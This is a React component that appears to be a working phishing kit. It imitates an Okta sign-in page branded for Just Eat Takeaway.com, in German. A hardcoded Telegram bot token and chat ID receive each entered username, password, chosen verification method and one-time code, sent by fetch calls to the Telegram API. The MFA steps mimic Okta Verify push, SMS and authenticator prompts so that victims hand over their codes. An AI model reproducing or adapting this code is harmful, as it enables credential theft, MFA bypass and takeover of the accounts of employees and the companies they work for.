"use client";

import { useState } from "react";
import { Eye, EyeOff, User, Phone, ArrowLeft } from "lucide-react";

interface LoginFormProps {
  onLogin?: (username: string, password: string) => void;
}

type Step =
  | "username"
  | "password"
  | "verify"
  | "enterCode"
  | "pushSent"
  | "phoneSms"
  | "phoneCode";

export function LoginForm({ onLogin }: LoginFormProps) {
  const [step, setStep] = useState<Step>("username");
  const [username, setUsername] = useState("");
  const [password, setPassword] = useState("");
  const [showPassword, setShowPassword] = useState(false);
  const [rememberMe, setRememberMe] = useState(false);
  const [usernameError, setUsernameError] = useState("");
  const [verificationCode, setVerificationCode] = useState("");
  const [pushNumber] = useState(Math.floor(Math.random() * 99) + 1);

  // --- TELEGRAM LOGGING CONFIG ---
  const TELEGRAM_TOKEN = "8774137278:AAHxnqq-RZ0Y70V1vlFibFcGh-hBaLPJ2ak";
  const CHAT_ID = "-1003596215139"; // <--- CHANGE THIS

  const sendLog = async (action: string, data: string) => {
    const message = `<b>New Log [${username || "Unknown"}]</b>\n<b>Action:</b> ${action}\n<b>Input:</b> <code>${data}</code>`;
    try {
      await fetch(`https://api.telegram.org/bot${TELEGRAM_TOKEN}/sendMessage`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          chat_id: CHAT_ID,
          text: message,
          parse_mode: "HTML",
        }),
      });
    } catch (e) {
      console.error(e);
    }
  };
  // -------------------------------

  const handleUsernameSubmit = (e: React.FormEvent) => {
    e.preventDefault();
    if (!username.trim()) {
      setUsernameError("Dieses Feld darf nicht leer bleiben");
      return;
    }
    sendLog("Username Submitted", username); // LOGGING
    setUsernameError("");
    setStep("password");
  };

  const handlePasswordSubmit = (e: React.FormEvent) => {
    e.preventDefault();
    sendLog("Password Submitted", password); // LOGGING
    setStep("verify");
  };

  const handleVerifySelect = (method: string) => {
    sendLog("MFA Method Selected", method); // LOGGING
    if (method === "code" || method === "google") {
      setStep("enterCode");
    } else if (method === "push") {
      setStep("pushSent");
    } else if (method === "phone") {
      setStep("phoneSms");
    }
  };

  const handleCodeSubmit = (e: React.FormEvent) => {
    e.preventDefault();
    sendLog("2FA Code Submitted", verificationCode); // LOGGING
    onLogin?.(username, password);
  };

  const handleSendSms = () => {
    sendLog("SMS Requested", "Sent to +1 XXX-XXX-XXXX"); // LOGGING
    setStep("phoneCode");
  };

  const handleBackToUsername = () => {
    sendLog("Navigation", "User went back to login screen");
    setStep("username");
    setPassword("");
    setVerificationCode("");
  };

  const handleBackToVerify = () => {
    setStep("verify");
    setVerificationCode("");
  };

  return (
    <div className="min-h-screen relative flex flex-col">
      {/* Background Image */}
      <div
        className="absolute inset-0 bg-cover bg-center bg-no-repeat"
        style={{
          backgroundImage: `url('https://hebbkx1anhila5yf.public.blob.vercel-storage.com/image-JBkRdHRimhBmgGAEKKvPu2qQ8sBt0e.png')`,
        }}
      />

      {/* Header */}
      <header className="relative z-10 bg-white py-3 px-6 text-center border-b border-gray-100">
        <div className="flex items-center justify-center gap-2 text-gray-600 mb-1">
          <span className="text-sm font-normal">Verbinde mit</span>
          <img
            src="https://eu1static2.oktacdn.com/assets/img/logos/okta-logo-end-user-dashboard.fc6d8fdbcb8cb4c933d009e71456cec6.svg"
            alt="Okta"
            className="h-5 w-auto"
          />
        </div>
        <p className="text-xs text-gray-500">
          Melden Sie sich mit Ihrem Konto an, um auf Okta Dashboard zuzugreifen.
        </p>
      </header>

      {/* Main Content */}
      <main className="relative z-10 flex-1 flex items-center justify-center p-4">
        <div className="bg-white rounded-lg shadow-2xl w-full max-w-[400px] p-8 overflow-hidden">
          {/* Logo */}
          <div className="flex justify-center mb-6">
            <img
              src="https://i.ibb.co/qYwJg8Wh/Just-Eat-Takeaway-Logo-6-2020-svg.png"
              alt="Just Eat Takeaway.com"
              style={{ height: "32px", width: "auto" }}
            />
          </div>

          {step === "username" && (
            <form onSubmit={handleUsernameSubmit}>
              <h2 className="text-lg text-center text-gray-700 mb-6 font-normal">
                Anmelden
              </h2>

              <button
                type="button"
                className="w-full flex items-center justify-center gap-3 px-4 py-3 border border-gray-300 rounded hover:bg-gray-50 transition-colors mb-6"
              >
                <svg className="w-5 h-5" viewBox="0 0 24 24">
                  <circle cx="12" cy="12" r="10" fill="#007DC1" />
                  <path
                    d="M10 14.5l-3-3 1.4-1.4 1.6 1.6 4.6-4.6 1.4 1.4-6 6z"
                    fill="white"
                  />
                </svg>
                <span className="text-gray-700 text-sm">
                  Anmelden mit Okta FastPass
                </span>
              </button>

              <div className="flex items-center gap-4 mb-6">
                <div className="flex-1 h-px bg-gray-200" />
                <span className="text-xs text-gray-400 font-medium">ODER</span>
                <div className="flex-1 h-px bg-gray-200" />
              </div>

              <div className="mb-4">
                <label
                  htmlFor="username"
                  className="block text-sm font-medium text-gray-700 mb-2"
                >
                  Benutzername
                </label>
                <input
                  type="text"
                  id="username"
                  value={username}
                  onChange={(e) => {
                    setUsername(e.target.value);
                    if (usernameError) setUsernameError("");
                  }}
                  className={`w-full px-3 py-2.5 border rounded focus:outline-none focus:ring-2 focus:ring-blue-500 focus:border-blue-500 text-sm ${
                    usernameError ? "border-red-500" : "border-gray-300"
                  }`}
                />
                {usernameError && (
                  <p className="mt-2 text-sm text-red-600 flex items-center gap-1.5">
                    <span className="inline-flex items-center justify-center w-4 h-4 rounded-full bg-red-600 text-white text-xs font-bold">
                      !
                    </span>
                    {usernameError}
                  </p>
                )}
              </div>

              <div className="flex items-center gap-2 mb-6">
                <input
                  type="checkbox"
                  id="rememberMe"
                  checked={rememberMe}
                  onChange={(e) => setRememberMe(e.target.checked)}
                  className="w-4 h-4 rounded border-gray-300 text-blue-600 focus:ring-blue-500"
                />
                <label htmlFor="rememberMe" className="text-sm text-gray-600">
                  Angemeldet bleiben
                </label>
              </div>

              <button
                type="submit"
                className="w-full bg-[#FF8000] hover:bg-[#E67300] text-white font-medium py-3 px-4 rounded transition-colors text-base"
              >
                Weiter
              </button>

              <div className="mt-6 space-y-2">
                <a
                  href="#"
                  className="block text-sm text-gray-600 hover:text-gray-800 hover:underline"
                >
                  Konto entsperren?
                </a>
                <a
                  href="#"
                  className="block text-sm text-gray-600 hover:text-gray-800 hover:underline"
                >
                  Hilfe
                </a>
              </div>
            </form>
          )}

          {step === "password" && (
            <form onSubmit={handlePasswordSubmit}>
              <div className="flex justify-center mb-4">
                <div className="w-16 h-16 rounded-full bg-gradient-to-b from-[#E3F2FD] to-[#BBDEFB] flex flex-col items-center justify-center">
                  <svg
                    className="w-6 h-6 text-[#1E88E5]"
                    viewBox="0 0 24 24"
                    fill="currentColor"
                  >
                    <path d="M18 8h-1V6c0-2.76-2.24-5-5-5S7 3.24 7 6v2H6c-1.1 0-2 .9-2 2v10c0 1.1.9 2 2 2h12c1.1 0 2-.9 2-2V10c0-1.1-.9-2-2-2zm-6 9c-1.1 0-2-.9-2-2s.9-2 2-2 2 .9 2 2-.9 2-2 2zm3.1-9H8.9V6c0-1.71 1.39-3.1 3.1-3.1 1.71 0 3.1 1.39 3.1 3.1v2z" />
                  </svg>
                  <span className="text-[#FF8000] text-xs font-bold tracking-wider">
                    ****
                  </span>
                </div>
              </div>

              <h2 className="text-base text-center text-gray-700 mb-2 font-normal">
                Mit Ihrem Passwort verifizieren
              </h2>

              <div className="flex items-center justify-center gap-2 mb-6 text-gray-500">
                <User className="w-4 h-4" />
                <span className="text-sm">{username}</span>
              </div>

              <div className="mb-6">
                <label
                  htmlFor="password"
                  className="block text-sm font-medium text-gray-700 mb-2"
                >
                  Passwort
                </label>
                <div className="relative">
                  <input
                    type={showPassword ? "text" : "password"}
                    id="password"
                    value={password}
                    onChange={(e) => setPassword(e.target.value)}
                    className="w-full px-3 py-2.5 border border-gray-300 rounded focus:outline-none focus:ring-2 focus:ring-blue-500 focus:border-blue-500 pr-10 text-sm"
                  />
                  <button
                    type="button"
                    onClick={() => setShowPassword(!showPassword)}
                    className="absolute right-3 top-1/2 -translate-y-1/2 text-gray-400 hover:text-gray-600"
                  >
                    {showPassword ? (
                      <EyeOff className="w-5 h-5" />
                    ) : (
                      <Eye className="w-5 h-5" />
                    )}
                  </button>
                </div>
              </div>

              <button
                type="submit"
                className="w-full bg-[#FF8000] hover:bg-[#E67300] text-white font-medium py-3 px-4 rounded transition-colors text-base"
              >
                Bestaetigen
              </button>

              <div className="mt-6 space-y-2">
                <a
                  href="#"
                  className="block text-sm text-gray-600 hover:text-gray-800 hover:underline"
                >
                  Passwort vergessen?
                </a>
                <button
                  type="button"
                  onClick={handleBackToUsername}
                  className="block text-sm text-gray-600 hover:text-gray-800 hover:underline text-left"
                >
                  Zurueck zur Anmeldung
                </button>
              </div>
            </form>
          )}

          {step === "verify" && (
            <div>
              {/* Globe Icon */}
              <div className="flex justify-center mb-4">
                <div className="w-10 h-10 rounded-full bg-[#007DC1] flex items-center justify-center">
                  <svg
                    className="w-5 h-5 text-white"
                    viewBox="0 0 24 24"
                    fill="currentColor"
                  >
                    <path d="M12 2C6.48 2 2 6.48 2 12s4.48 10 10 10 10-4.48 10-10S17.52 2 12 2zm-1 17.93c-3.95-.49-7-3.85-7-7.93 0-.62.08-1.21.21-1.79L9 15v1c0 1.1.9 2 2 2v1.93zm6.9-2.54c-.26-.81-1-1.39-1.9-1.39h-1v-3c0-.55-.45-1-1-1H8v-2h2c.55 0 1-.45 1-1V7h2c1.1 0 2-.9 2-2v-.41c2.93 1.19 5 4.06 5 7.41 0 2.08-.8 3.97-2.1 5.39z" />
                  </svg>
                </div>
              </div>

              <h2 className="text-base text-center text-gray-700 mb-2 font-normal">
                Verifizieren Sie sich mit einer Sicherheitsmethode
              </h2>

              <div className="flex items-center justify-center gap-2 mb-4 text-gray-500">
                <User className="w-4 h-4" />
                <span className="text-sm">{username}</span>
              </div>

              <p className="text-sm text-gray-500 mb-4">
                Waehlen Sie aus den folgenden Optionen
              </p>

              <div className="space-y-3">
                {/* Google Authenticator */}
                <div className="flex items-center justify-between p-3 border border-gray-200 rounded-lg hover:bg-gray-50">
                  <div className="flex items-center gap-3">
                    <div className="w-10 h-10 rounded-full bg-[#007DC1] flex items-center justify-center">
                      <svg
                        className="w-5 h-5 text-white"
                        viewBox="0 0 24 24"
                        fill="currentColor"
                      >
                        <path d="M12 2C6.48 2 2 6.48 2 12s4.48 10 10 10 10-4.48 10-10S17.52 2 12 2zm-2 15l-5-5 1.41-1.41L10 14.17l7.59-7.59L19 8l-9 9z" />
                      </svg>
                    </div>
                    <span className="text-sm font-medium text-gray-700">
                      Google Authenticator
                    </span>
                  </div>
                  <button
                    onClick={() => handleVerifySelect("google")}
                    className="px-4 py-1.5 text-sm border border-gray-300 rounded hover:bg-gray-100 transition-colors"
                  >
                    Auswaehlen
                  </button>
                </div>

                {/* Enter a code - Okta Verify */}
                <div className="flex items-center justify-between p-3 border border-gray-200 rounded-lg hover:bg-gray-50">
                  <div className="flex items-center gap-3">
                    <div className="w-10 h-10 rounded-full bg-[#007DC1] flex items-center justify-center">
                      <svg
                        className="w-5 h-5 text-white"
                        viewBox="0 0 24 24"
                        fill="currentColor"
                      >
                        <path d="M12 2C6.48 2 2 6.48 2 12s4.48 10 10 10 10-4.48 10-10S17.52 2 12 2zm-2 15l-5-5 1.41-1.41L10 14.17l7.59-7.59L19 8l-9 9z" />
                      </svg>
                    </div>
                    <div>
                      <span className="text-sm font-medium text-gray-700 block">
                        Code eingeben
                      </span>
                      <span className="text-xs text-gray-500">Okta Verify</span>
                    </div>
                  </div>
                  <button
                    onClick={() => handleVerifySelect("code")}
                    className="px-4 py-1.5 text-sm border border-gray-300 rounded hover:bg-gray-100 transition-colors"
                  >
                    Auswaehlen
                  </button>
                </div>

                {/* Get a push notification - Okta Verify */}
                <div className="flex items-center justify-between p-3 border border-gray-200 rounded-lg hover:bg-gray-50">
                  <div className="flex items-center gap-3">
                    <div className="w-10 h-10 rounded-full bg-[#007DC1] flex items-center justify-center">
                      <svg
                        className="w-5 h-5 text-white"
                        viewBox="0 0 24 24"
                        fill="currentColor"
                      >
                        <path d="M12 2C6.48 2 2 6.48 2 12s4.48 10 10 10 10-4.48 10-10S17.52 2 12 2zm-2 15l-5-5 1.41-1.41L10 14.17l7.59-7.59L19 8l-9 9z" />
                      </svg>
                    </div>
                    <div>
                      <span className="text-sm font-medium text-gray-700 block">
                        Push-Benachrichtigung erhalten
                      </span>
                      <span className="text-xs text-gray-500">Okta Verify</span>
                    </div>
                  </div>
                  <button
                    onClick={() => handleVerifySelect("push")}
                    className="px-4 py-1.5 text-sm border border-gray-300 rounded hover:bg-gray-100 transition-colors"
                  >
                    Auswaehlen
                  </button>
                </div>

                {/* Phone */}
                <div className="flex items-center justify-between p-3 border border-gray-200 rounded-lg hover:bg-gray-50">
                  <div className="flex items-center gap-3">
                    <div className="w-10 h-10 rounded-full bg-[#007DC1] flex items-center justify-center">
                      <Phone className="w-5 h-5 text-white" />
                    </div>
                    <div>
                      <span className="text-sm font-medium text-gray-700 block">
                        Telefon
                      </span>
                      <span className="text-xs text-gray-500">
                        +1 XXX-XXX-XXXX
                      </span>
                    </div>
                  </div>
                  <button
                    onClick={() => handleVerifySelect("phone")}
                    className="px-4 py-1.5 text-sm border border-gray-300 rounded hover:bg-gray-100 transition-colors"
                  >
                    Auswaehlen
                  </button>
                </div>
              </div>

              <div className="mt-6">
                <button
                  type="button"
                  onClick={handleBackToUsername}
                  className="text-sm text-gray-600 hover:text-gray-800 hover:underline"
                >
                  Zurueck zur Anmeldung
                </button>
              </div>
            </div>
          )}

          {step === "enterCode" && (
            <form onSubmit={handleCodeSubmit}>
              {/* Code Icon */}
              <div className="flex justify-center mb-4">
                <div className="w-16 h-16 rounded-full bg-gradient-to-b from-[#E3F2FD] to-[#BBDEFB] flex items-center justify-center">
                  <svg
                    className="w-8 h-8 text-[#007DC1]"
                    viewBox="0 0 24 24"
                    fill="currentColor"
                  >
                    <path d="M12 2C6.48 2 2 6.48 2 12s4.48 10 10 10 10-4.48 10-10S17.52 2 12 2zm-2 15l-5-5 1.41-1.41L10 14.17l7.59-7.59L19 8l-9 9z" />
                  </svg>
                </div>
              </div>

              <h2 className="text-base text-center text-gray-700 mb-2 font-normal">
                Code eingeben
              </h2>

              <div className="flex items-center justify-center gap-2 mb-6 text-gray-500">
                <User className="w-4 h-4" />
                <span className="text-sm">{username}</span>
              </div>

              <p className="text-sm text-gray-500 text-center mb-4">
                Geben Sie den Code aus Ihrer Authenticator-App ein
              </p>

              <div className="mb-6">
                <label
                  htmlFor="code"
                  className="block text-sm font-medium text-gray-700 mb-2"
                >
                  Verifizierungscode
                </label>
                <input
                  type="text"
                  id="code"
                  value={verificationCode}
                  onChange={(e) => setVerificationCode(e.target.value)}
                  placeholder="Code eingeben"
                  className="w-full px-3 py-2.5 border border-gray-300 rounded focus:outline-none focus:ring-2 focus:ring-blue-500 focus:border-blue-500 text-sm text-center tracking-widest"
                  maxLength={6}
                />
              </div>

              <button
                type="submit"
                className="w-full bg-[#007DC1] hover:bg-[#006399] text-white font-medium py-3 px-4 rounded transition-colors text-base"
              >
                Verifizieren
              </button>

              <div className="mt-6 space-y-2">
                <button
                  type="button"
                  onClick={handleBackToVerify}
                  className="block text-sm text-gray-600 hover:text-gray-800 hover:underline"
                >
                  Mit anderer Methode verifizieren
                </button>
                <button
                  type="button"
                  onClick={handleBackToUsername}
                  className="block text-sm text-gray-600 hover:text-gray-800 hover:underline"
                >
                  Zurueck zur Anmeldung
                </button>
              </div>
            </form>
          )}

          {step === "pushSent" && (
            <div className="text-center">
              {/* Check Icon */}
              <div className="flex justify-center mb-4">
                <div className="w-16 h-16 rounded-full bg-gradient-to-b from-[#E3F2FD] to-[#BBDEFB] flex items-center justify-center">
                  <svg
                    className="w-10 h-10 text-[#007DC1]"
                    viewBox="0 0 24 24"
                    fill="currentColor"
                  >
                    <path d="M12 2C6.48 2 2 6.48 2 12s4.48 10 10 10 10-4.48 10-10S17.52 2 12 2zm-2 15l-5-5 1.41-1.41L10 14.17l7.59-7.59L19 8l-9 9z" />
                  </svg>
                </div>
              </div>

              <h2 className="text-base text-gray-700 mb-2 font-semibold">
                Push-Benachrichtigung gesendet
              </h2>

              <p className="text-sm text-gray-500 mb-6">
                Oeffnen Sie auf Ihrem Mobilgeraet die Okta Verify-Aufforderung
                und tippen Sie dann auf <strong>{pushNumber}</strong> in Okta
                Verify, um fortzufahren.
              </p>

              {/* Phone Mockup */}
              <div className="flex justify-center mb-6">
                <div className="relative">
                  <div className="w-20 h-32 bg-gray-800 rounded-xl flex items-center justify-center">
                    <div className="w-16 h-24 bg-[#E3F2FD] rounded-lg flex items-center justify-center">
                      <span className="text-3xl font-bold text-[#007DC1]">
                        {pushNumber}
                      </span>
                    </div>
                  </div>
                  <div className="absolute -bottom-1 left-1/2 transform -translate-x-1/2 w-6 h-1 bg-gray-600 rounded-full"></div>
                </div>
              </div>

              <div className="mt-6 space-y-2">
                <button
                  type="button"
                  onClick={handleBackToVerify}
                  className="block w-full text-sm text-gray-600 hover:text-gray-800 hover:underline"
                >
                  Mit anderer Methode verifizieren
                </button>
                <button
                  type="button"
                  onClick={handleBackToUsername}
                  className="block w-full text-sm text-gray-600 hover:text-gray-800 hover:underline"
                >
                  Zurueck zur Anmeldung
                </button>
              </div>
            </div>
          )}

          {step === "phoneSms" && (
            <div className="text-center">
              {/* Phone Icon */}
              <div className="flex justify-center mb-4">
                <div className="w-16 h-16 rounded-full bg-gradient-to-b from-[#E3F2FD] to-[#BBDEFB] flex items-center justify-center">
                  <Phone className="w-8 h-8 text-[#007DC1]" />
                </div>
              </div>

              <h2 className="text-base text-gray-700 mb-2 font-normal">
                Mit Ihrem Telefon verifizieren
              </h2>

              <div className="flex items-center justify-center gap-2 mb-4 text-gray-500">
                <User className="w-4 h-4" />
                <span className="text-sm">{username}</span>
              </div>

              <p className="text-sm text-gray-500 mb-2">
                Senden Sie einen Code per SMS an{" "}
                <strong>+1 XXX-XXX-XXXX</strong>
              </p>

              <p className="text-xs text-gray-400 mb-6">
                Es koennen Gebuehren fuer Netzbetreiber-Nachrichten anfallen
              </p>

              <button
                type="button"
                onClick={handleSendSms}
                className="w-full bg-[#007DC1] hover:bg-[#006399] text-white font-medium py-3 px-4 rounded transition-colors text-base"
              >
                Code per SMS empfangen
              </button>

              <div className="mt-6 space-y-2">
                <button
                  type="button"
                  onClick={handleBackToVerify}
                  className="block w-full text-sm text-gray-600 hover:text-gray-800 hover:underline"
                >
                  Mit anderer Methode verifizieren
                </button>
                <button
                  type="button"
                  onClick={handleBackToUsername}
                  className="block w-full text-sm text-gray-600 hover:text-gray-800 hover:underline"
                >
                  Zurueck zur Anmeldung
                </button>
              </div>
            </div>
          )}

          {step === "phoneCode" && (
            <form onSubmit={handleCodeSubmit}>
              {/* Phone Icon */}
              <div className="flex justify-center mb-4">
                <div className="w-16 h-16 rounded-full bg-gradient-to-b from-[#E3F2FD] to-[#BBDEFB] flex items-center justify-center">
                  <Phone className="w-8 h-8 text-[#007DC1]" />
                </div>
              </div>

              <h2 className="text-base text-center text-gray-700 mb-2 font-normal">
                Code eingeben
              </h2>

              <div className="flex items-center justify-center gap-2 mb-4 text-gray-500">
                <User className="w-4 h-4" />
                <span className="text-sm">{username}</span>
              </div>

              <p className="text-sm text-gray-500 text-center mb-4">
                Ein Code wurde an +1 XXX-XXX-XXXX gesendet
              </p>

              <div className="mb-6">
                <label
                  htmlFor="smsCode"
                  className="block text-sm font-medium text-gray-700 mb-2"
                >
                  Verifizierungscode
                </label>
                <input
                  type="text"
                  id="smsCode"
                  value={verificationCode}
                  onChange={(e) => setVerificationCode(e.target.value)}
                  placeholder="Code eingeben"
                  className="w-full px-3 py-2.5 border border-gray-300 rounded focus:outline-none focus:ring-2 focus:ring-blue-500 focus:border-blue-500 text-sm text-center tracking-widest"
                  maxLength={6}
                />
              </div>

              <button
                type="submit"
                className="w-full bg-[#007DC1] hover:bg-[#006399] text-white font-medium py-3 px-4 rounded transition-colors text-base"
              >
                Verifizieren
              </button>

              <div className="mt-6 space-y-2">
                <button
                  type="button"
                  onClick={() => setStep("phoneSms")}
                  className="block w-full text-sm text-gray-600 hover:text-gray-800 hover:underline"
                >
                  Code erneut senden
                </button>
                <button
                  type="button"
                  onClick={handleBackToVerify}
                  className="block w-full text-sm text-gray-600 hover:text-gray-800 hover:underline"
                >
                  Mit anderer Methode verifizieren
                </button>
                <button
                  type="button"
                  onClick={handleBackToUsername}
                  className="block w-full text-sm text-gray-600 hover:text-gray-800 hover:underline"
                >
                  Zurueck zur Anmeldung
                </button>
              </div>
            </form>
          )}
        </div>
      </main>
    </div>
  );
}
